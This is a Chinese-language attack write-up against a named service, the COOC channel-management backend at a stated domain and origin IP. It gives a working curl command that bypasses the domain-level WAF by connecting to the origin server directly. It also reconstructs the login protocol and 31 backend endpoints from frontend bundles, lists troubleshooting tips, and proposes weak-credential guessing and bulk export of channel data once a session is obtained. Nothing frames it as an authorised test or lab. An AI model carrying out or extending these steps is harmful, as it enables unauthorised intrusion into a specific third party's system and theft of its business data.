# COOC 渠道管理后台 API：源站直连绕过域名级 WAF + 登录协议/接口面还原

## 前置条件
- 能直连源站 IP（不走 CDN/网关拦截层）
- Host 头指定 coocapi 域名
- 已拿到 COOC 前端 SPA 的静态资源（主 bundle + 懒加载 chunk）

## 复现步骤

### 1) 确认源站后端存活（绕过域名级 403 拦截）
```
curl --noproxy '*' -sk -X POST 'https://103.41.0.227/channelManager/user/login.do' \
  -H 'Host: coocapi.shurongdai.cn' -H 'Content-Type: application/json' \
  -d '{"username":"admin"}'
```
判据：返回业务网关 JSON（HTTP 200 + code:20008），而非 403 拦截页或维护页：
```
HTTP/1.1 200
{"code":20008,"message":"缺少必要参数，请检查请求参数是否正确.","auth":null}
```
对照：网关拦截层 IP（如中间层节点）上同路径 getCaptcha → 定制 403 网关拦截页、login → 维护页，证明拦截按域名生效，源站直连可绕过。

### 2) 前端 bundle 解析（还原 API 面）
- 从源站 `https://<源站IP>/assets/index-*.js`（Host 指向前端域）拉主 bundle（约 105KB）+ 4 个懒加载 chunk + vendor（约 1.5MB），grep `.do` 共提取 31 个后端接口。
- API base：`https://coocapi.shurongdai.cn`（production）；`window.__rootData.env!=="production"` 时切 dymapi / orion:8443。
- 请求构造器对 login/getCaptcha 不带 uid/Authorization 头。

### 3) 登录协议（已完整还原）
POST /channelManager/user/login.do，body：
```
{
  "unionId": "<手机号>",
  "password": "<Sa(E.password).slice(0,32) 处理后的哈希>",
  "graphicVerificationCode": "<图形验证码>",
  "graphicId": "<验证码id>",
  "appId": 12,
  "osType": 1,
  "deviceId": "1"
}
```
注：Sa() 为压缩形态，特征疑似 md5 类 hex 截断 32 位，未完全还原；创建渠道账号的加密函数 k() 同样未完全还原。

### 4) 已知接口面（31 个 .do，关键几个）
- /channelId/getChannelIdList.do
- /channelAuthority/addChannelNameAuth.do
- /channelIdMapping/addChannelIdMapping.do
- /channelIdMapping/batchImportChannelIdMapping.do
- /channelIdMapping/downloadBatchImportTemplate.do
- /channelManager/channelIdMapping/downloadChannelIdMappingListFile.do（渠道映射数据导出）
- /user/addChannelUser.do（创建渠道账号）
- /channelDataAuthority/getChannelDataAuthorityList.do

## 失败常见原因
- 走了网关/中间层节点 IP → 域名级 403 拦截页（换源站 A 记录直连）
- 路径拼错（/user/login 而非 /channelManager/user/login.do）→ 404 维护页
- /api/mockLogin.do、/api/account/getCaptcha.do 在该源站未部署（404 维护页）
- 走了 80 端口 → 301，需 https

## 后续可测方向
- 常见渠道账号/密码对 login.do 弱凭据
- 拿到有效会话后用 downloadChannelIdMappingListFile 等导出渠道数据
- 经 dymapi dev 网关（CNAME testenv.*，80 403 存活）测 .do 接口可用性